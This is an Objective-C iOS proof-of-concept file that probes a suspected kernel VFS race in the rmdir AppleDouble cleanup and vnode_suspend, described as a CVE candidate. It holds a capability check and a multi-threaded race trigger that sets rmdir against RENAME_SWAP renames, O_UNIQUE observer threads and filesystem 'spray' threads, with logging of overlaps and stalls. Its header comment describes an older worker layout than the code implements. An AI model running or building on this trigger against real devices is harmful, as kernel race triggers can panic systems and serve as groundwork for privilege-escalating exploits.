// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v7 probe: rmdir vs swap overlap with lookup/O_UNIQUE observers ---

#ifndef RENAME_SWAP
#define RENAME_SWAP 0x00000002
#endif

#define V7_ORPHANS        16
#define V7_DELAY_COUNT    14
static const int v7_delays_us[V7_DELAY_COUNT] = {
    0, 5, 10, 15, 20, 30, 40, 50, 65, 80, 100, 130, 160, 200
};
#define V7_SECS           25.0
#define V7_DONE_TIMEOUT   2.0
#define V7_OBSERVERS      2
#define V7_SPRAY_THREADS  2

static char g_v7_dirD[PATH_MAX];
static char g_v7_dirE[PATH_MAX];
static char g_v7_spray_base[PATH_MAX];

static atomic_int g_v7_spray_stop;
static atomic_int g_v7_wstop;
static atomic_int g_v7_go;
static atomic_int g_v7_done;
static atomic_int g_v7_delay_us;
static atomic_int g_v7_rc;

static atomic_int g_v7_rm_ok, g_v7_rm_enoent, g_v7_rm_other;
static atomic_int g_v7_sw_ok, g_v7_sw_enoent, g_v7_sw_other;
static atomic_int g_v7_obs_ops;
static atomic_int g_v7_obs_other;

static void v7_reset_phase(void) {
    atomic_store(&g_v7_wstop, 0);
    atomic_store(&g_v7_go, 0);
    atomic_store(&g_v7_done, 0);
    atomic_store(&g_v7_delay_us, 0);
    atomic_store(&g_v7_rc, 0);
}

static void v7_reset_epoch_counters(void) {
    atomic_store(&g_v7_rm_ok, 0); atomic_store(&g_v7_rm_enoent, 0); atomic_store(&g_v7_rm_other, 0);
    atomic_store(&g_v7_sw_ok, 0); atomic_store(&g_v7_sw_enoent, 0); atomic_store(&g_v7_sw_other, 0);
    atomic_store(&g_v7_obs_ops, 0); atomic_store(&g_v7_obs_other, 0);
}

static void v7_busy_wait_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static void *v7_rmdir_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v7_go);
        if (g == last) {
            if (atomic_load(&g_v7_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        int d = atomic_load(&g_v7_delay_us);
        if (d > 0) v7_busy_wait_us(d);
        errno = 0;
        int rr = rmdir(g_v7_dirD);
        int ee = errno;
        if (rr == 0) atomic_fetch_add(&g_v7_rm_ok, 1);
        else if (ee == ENOENT) atomic_fetch_add(&g_v7_rm_enoent, 1);
        else { atomic_fetch_add(&g_v7_rm_other, 1); atomic_store(&g_v7_rc, ee); }
        atomic_fetch_add(&g_v7_done, 1);
    }
    return NULL;
}

static void *v7_swap_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v7_go);
        if (g == last) {
            if (atomic_load(&g_v7_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = renamex_np(g_v7_dirD, g_v7_dirE, RENAME_SWAP);
        int ee = errno;
        if (rr == 0) atomic_fetch_add(&g_v7_sw_ok, 1);
        else if (ee == ENOENT) atomic_fetch_add(&g_v7_sw_enoent, 1);
        else { atomic_fetch_add(&g_v7_sw_other, 1); atomic_store(&g_v7_rc, ee); }
        atomic_fetch_add(&g_v7_done, 1);
    }
    return NULL;
}

static void *v7_observer_worker(void *arg) {
    int id = (int)(intptr_t)arg;
    char fD[PATH_MAX], fE[PATH_MAX], oD[PATH_MAX], oE[PATH_MAX];
    snprintf(fD, sizeof fD, "%s/._f000", g_v7_dirD);
    snprintf(fE, sizeof fE, "%s/._f000", g_v7_dirE);
    snprintf(oD, sizeof oD, "%s/._ob%d", g_v7_dirD, id);
    snprintf(oE, sizeof oE, "%s/._ob%d", g_v7_dirE, id);
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v7_go);
        if (g == last) {
            if (atomic_load(&g_v7_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        // A burst of path lookups / O_UNIQUE opens / create+unlink inside D and E
        for (int k = 0; k < 6; k++) {
            int fd = open(fD, O_RDONLY | O_UNIQUE);
            if (fd >= 0) close(fd);
            struct stat st;
            stat(fE, &st);
            fd = open(fE, O_RDONLY | O_UNIQUE);
            if (fd >= 0) close(fd);
            stat(fD, &st);
            fd = open(oD, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (fd >= 0) close(fd);
            unlink(oD);
            fd = open(oE, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (fd >= 0) close(fd);
            unlink(oE);
            atomic_fetch_add(&g_v7_obs_ops, 1);
        }
        atomic_fetch_add(&g_v7_done, 1);
    }
    return NULL;
}

static int v7_exists(const char *p) {
    struct stat st;
    return stat(p, &st) == 0;
}

static void *v7_spray_worker(void *arg) {
    int id = (int)(intptr_t)arg;
    char base[PATH_MAX], p1[PATH_MAX], p2[PATH_MAX], f1[PATH_MAX];
    snprintf(base, sizeof base, "%s/s%d", g_v7_spray_base, id);
    mkdir(base, 0700);
    unsigned n = (unsigned)id * 29u + 3u;
    for (;;) {
        if (atomic_load(&g_v7_spray_stop)) break;
        for (int k = 0; k < 8; k++) {
            n = n * 1103515245u + 12345u;
            int a = (int)((n >> 16) & 0x1f);
            snprintf(p1, sizeof p1, "%s/a%02d", base, a);
            snprintf(p2, sizeof p2, "%s/b%02d", base, a);
            snprintf(f1, sizeof f1, "%s/f%02d", base, a);
            mkdir(p1, 0700);
            int fd = open(f1, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (fd >= 0) { write(fd, "x", 1); close(fd); }
            rename(p1, p2);
            rename(p2, p1);
            unlink(f1);
            rmdir(p1);
            rmdir(p2);
        }
        usleep(20);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnrace7: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race7"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    snprintf(g_v7_spray_base, sizeof g_v7_spray_base, "%s/spray", base.UTF8String);
    mkdir(g_v7_spray_base, 0700);
    snprintf(g_v7_dirD, sizeof g_v7_dirD, "%s/d", base.UTF8String);
    snprintf(g_v7_dirE, sizeof g_v7_dirE, "%s/e", base.UTF8String);

    [[ProbeLog shared] log:@"vnrace7: start (v7) rmdir vs swap overlap + lookup/O_UNIQUE observers + spray"];

    atomic_store(&g_v7_spray_stop, 0);
    pthread_t spray[V7_SPRAY_THREADS];
    int spray_n = 0;
    for (int i = 0; i < V7_SPRAY_THREADS; i++) {
        if (pthread_create(&spray[i], NULL, v7_spray_worker, (void *)(intptr_t)i) == 0) spray_n++;
    }

    v7_reset_phase();
    v7_reset_epoch_counters();
    pthread_t rth, sth, oth[V7_OBSERVERS];
    int rs = (pthread_create(&rth, NULL, v7_rmdir_worker, NULL) == 0);
    int ss = (pthread_create(&sth, NULL, v7_swap_worker, NULL) == 0);
    int os = 0;
    for (int i = 0; i < V7_OBSERVERS; i++) {
        if (pthread_create(&oth[i], NULL, v7_observer_worker, (void *)(intptr_t)i) == 0) os++;
    }
    int total = rs + ss + os;
    [[ProbeLog shared] log:@"vnrace7: workers rmdir=%d swap=%d observers=%d spray=%d", rs, ss, os, spray_n];

    int epoch = 0, aborted = 0, stall = 0;
    int c_overlap = 0, c_serial_swap = 0, c_rmdir_first = 0, c_other = 0;
    int d_epochs[V7_DELAY_COUNT] = {0}, d_overlap[V7_DELAY_COUNT] = {0}, d_serial[V7_DELAY_COUNT] = {0}, d_rmfirst[V7_DELAY_COUNT] = {0};
    int logged_overlap = 0, logged_unexp = 0;
    long tot_rm_ok = 0, tot_rm_eno = 0, tot_rm_ot = 0, tot_sw_ok = 0, tot_sw_eno = 0, tot_sw_ot = 0;
    long tot_obs_ops = 0;
    double t0 = vnl_now(), tlast = t0;

    while (total > 0) {
        double now = vnl_now();
        if (now - t0 >= V7_SECS) break;
        vnl_wipe_orphans(g_v7_dirD, V7_ORPHANS);
        vnl_wipe_orphans(g_v7_dirE, V7_ORPHANS);
        mkdir(g_v7_dirD, 0700); vnl_fill_orphans(g_v7_dirD, V7_ORPHANS);
        mkdir(g_v7_dirE, 0700); vnl_fill_orphans(g_v7_dirE, V7_ORPHANS);
        v7_reset_epoch_counters();
        int di = epoch % V7_DELAY_COUNT;
        int delay = v7_delays_us[di];
        atomic_store(&g_v7_delay_us, delay);
        atomic_store(&g_v7_done, 0);
        epoch++;
        double tg = vnl_now();
        atomic_store(&g_v7_go, epoch);
        while (atomic_load(&g_v7_done) < total && (vnl_now() - tg) < V7_DONE_TIMEOUT) usleep(100);
        double dur = (vnl_now() - tg) * 1e6;
        if (atomic_load(&g_v7_done) < total) {
            [[ProbeLog shared] log:@"vnrace7: STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                epoch, atomic_load(&g_v7_done), total, delay, V7_DONE_TIMEOUT];
            stall = 1; aborted = 1; break;
        }
        int rmo = atomic_load(&g_v7_rm_ok);
        int rmno = atomic_load(&g_v7_rm_enoent);
        int rmot = atomic_load(&g_v7_rm_other);
        int swok = atomic_load(&g_v7_sw_ok);
        int swno = atomic_load(&g_v7_sw_enoent);
        int swot = atomic_load(&g_v7_sw_other);
        int rcerr = atomic_load(&g_v7_rc);
        int oobs = atomic_load(&g_v7_obs_ops);
        int ooth = atomic_load(&g_v7_obs_other);
        tot_rm_ok += rmo; tot_rm_eno += rmno; tot_rm_ot += rmot;
        tot_sw_ok += swok; tot_sw_eno += swno; tot_sw_ot += swot;
        tot_obs_ops += oobs;
        d_epochs[di]++;
        int exD = v7_exists(g_v7_dirD), exE = v7_exists(g_v7_dirE);
        if (rmo >= 1 && swok >= 1 && exD && exE) {
            c_overlap++; d_overlap[di]++;
            if (logged_overlap < 20) {
                logged_overlap++;
                [[ProbeLog shared] log:@"vnrace7: OVERLAP epoch=%d delay=%dus rm_ok=%d sw_ok=%d obs_ops=%d exists{D=%d,E=%d} dur=%.0fus",
                    epoch, delay, rmo, swok, oobs, exD, exE, dur];
            }
        } else if (rmo >= 1 && swok >= 1 && !(exD && exE)) {
            c_serial_swap++; d_serial[di]++;
        } else if (rmo >= 1 && swok == 0) {
            c_rmdir_first++; d_rmfirst[di]++;
        } else {
            c_other++;
        }
        if ((rmot || swot || ooth) && logged_unexp < 20) {
            logged_unexp++;
            [[ProbeLog shared] log:@"vnrace7: UNEXPECTED epoch=%d delay=%dus rm{ok=%d,eno=%d,ot=%d} sw{ok=%d,eno=%d,ot=%d} obs_other=%d rc=%d exD=%d exE=%d",
                epoch, delay, rmo, rmno, rmot, swok, swno, swot, ooth, rcerr, exD, exE];
        }
        if (epoch <= 3) {
            [[ProbeLog shared] log:@"vnrace7: sample epoch=%d delay=%dus rm{ok=%d,eno=%d} sw{ok=%d,eno=%d} obs_ops=%d exists{D=%d,E=%d} dur=%.0fus",
                epoch, delay, rmo, rmno, swok, swno, oobs, exD, exE, dur];
        }
        // cleanup any observer marker files, then orphans and dirs
        char q[PATH_MAX];
        for (int i = 0; i < V7_OBSERVERS; i++) {
            snprintf(q, sizeof q, "%s/._ob%d", g_v7_dirD, i); unlink(q);
            snprintf(q, sizeof q, "%s/._ob%d", g_v7_dirE, i); unlink(q);
        }
        vnl_wipe_orphans(g_v7_dirD, V7_ORPHANS);
        vnl_wipe_orphans(g_v7_dirE, V7_ORPHANS);
        double tl = vnl_now();
        if (tl - tlast >= 5.0) {
            tlast = tl;
            [[ProbeLog shared] log:@"vnrace7: t=%.0fs epoch=%d overlap=%d serial_swap=%d rmdir_first=%d other=%d tot_rm{ok=%ld,eno=%ld} tot_sw{ok=%ld,eno=%ld} obs_ops=%ld",
                tl - t0, epoch, c_overlap, c_serial_swap, c_rmdir_first, c_other,
                tot_rm_ok, tot_rm_eno, tot_sw_ok, tot_sw_eno, tot_obs_ops];
        }
    }

    atomic_store(&g_v7_wstop, 1);
    if (!aborted && total > 0) {
        if (rs) pthread_join(rth, NULL);
        if (ss) pthread_join(sth, NULL);
        for (int i = 0; i < os; i++) pthread_join(oth[i], NULL);
    } else if (aborted) {
        [[ProbeLog shared] log:@"vnrace7: stall path - not joining stuck threads"];
    }
    atomic_store(&g_v7_spray_stop, 1);
    for (int i = 0; i < spray_n; i++) pthread_join(spray[i], NULL);

    [[ProbeLog shared] log:@"vnrace7: done epochs=%d overlap=%d serial_swap=%d rmdir_first=%d other=%d stalled=%d tot_rm{ok=%ld,eno=%ld,ot=%ld} tot_sw{ok=%ld,eno=%ld,ot=%ld} obs_ops=%ld",
        epoch, c_overlap, c_serial_swap, c_rmdir_first, c_other, stall,
        tot_rm_ok, tot_rm_eno, tot_rm_ot, tot_sw_ok, tot_sw_eno, tot_sw_ot, tot_obs_ops];
    for (int i = 0; i < V7_DELAY_COUNT; i++) {
        if (d_epochs[i]) [[ProbeLog shared] log:@"vnrace7: delay=%dus epochs=%d overlap=%d serial_swap=%d rmdir_first=%d",
            v7_delays_us[i], d_epochs[i], d_overlap[i], d_serial[i], d_rmfirst[i]];
    }

    [fm removeItemAtPath:base error:nil];
}
